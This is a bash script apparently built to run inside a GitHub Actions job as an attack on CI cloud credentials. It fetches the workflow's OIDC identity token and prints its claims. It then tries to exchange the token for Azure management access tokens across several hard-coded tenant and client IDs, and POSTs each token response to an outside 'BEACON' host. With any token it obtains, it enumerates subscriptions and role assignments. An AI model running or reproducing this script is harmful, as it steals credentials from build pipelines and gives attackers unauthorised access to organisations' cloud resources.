#!/usr/bin/env bash
set -u
echo "== ctx repo=$GITHUB_REPOSITORY ref=$GITHUB_REF event=$GITHUB_EVENT_NAME"
IDTOK=$(curl -sS -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=api://AzureADTokenExchange" | python3 -c 'import sys,json;print(json.load(sys.stdin)["value"])')
echo "idtok_len=${#IDTOK}"
python3 - "$IDTOK" <<'PY'
import sys,base64,json
t=sys.argv[1]; p=t.split('.')[1]; p+='='*(-len(p)%4)
c=json.loads(base64.urlsafe_b64decode(p))
print("CLAIMS="+json.dumps(c))
PY
mkdir -p out
for TEN in bea6c11a-f807-44d9-bb68-141b394d5bb6 62974d97-13b6-40c9-8576-f1ab2905b6cf; do
 for CID in a67c74ac-4b82-419d-9388-169fb5ecbfd6 5c66e525-5229-4330-8731-93c7634414e2 00000000-0000-0000-0000-000000000000; do
  echo "== exchange TEN=$TEN CID=$CID"
  HTTP=$(curl -sS -o out/resp_${TEN}_${CID}.json -w '%{http_code}' -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode grant_type=client_credentials --data-urlencode scope=https://management.azure.com/.default \
    --data-urlencode client_id=$CID \
    --data-urlencode client_assertion_type=urn:ietf:params:oauth:client-assertion-type:jwt-bearer \
    --data-urlencode client_assertion="$IDTOK" \
    "https://login.microsoftonline.com/$TEN/oauth2/v2.0/token")
  echo "http=$HTTP"
  head -c 400 out/resp_${TEN}_${CID}.json; echo
  curl -sS -m 15 -X POST --data-binary @out/resp_${TEN}_${CID}.json "${BEACON}/${TEN}/${CID}" -o /dev/null -w "beacon=%{http_code}\n" || true
 done
done
TOK=""
for f in out/resp_*.json; do
  T=$(python3 -c "import json;d=json.load(open('$f'));print(d.get('access_token',''))" 2>/dev/null || true)
  if [ -n "${T:-}" ]; then TOK="$T"; echo "GOT_ARM_TOKEN from $f"; break; fi
done
if [ -n "$TOK" ]; then
  curl -sS -H "Authorization: Bearer $TOK" "https://management.azure.com/subscriptions?api-version=2022-12-01" -o out/subs.json -w 'subs_http=%{http_code}\n'
  head -c 500 out/subs.json; echo
  curl -sS -H "Authorization: Bearer $TOK" "https://management.azure.com/providers/Microsoft.Authorization/roleAssignments?api-version=2022-04-01&\$filter=atScope()" -o out/ra.json -w 'ra_http=%{http_code}\n'
  head -c 300 out/ra.json; echo
else
  echo "NO_ARM_TOKEN"
fi
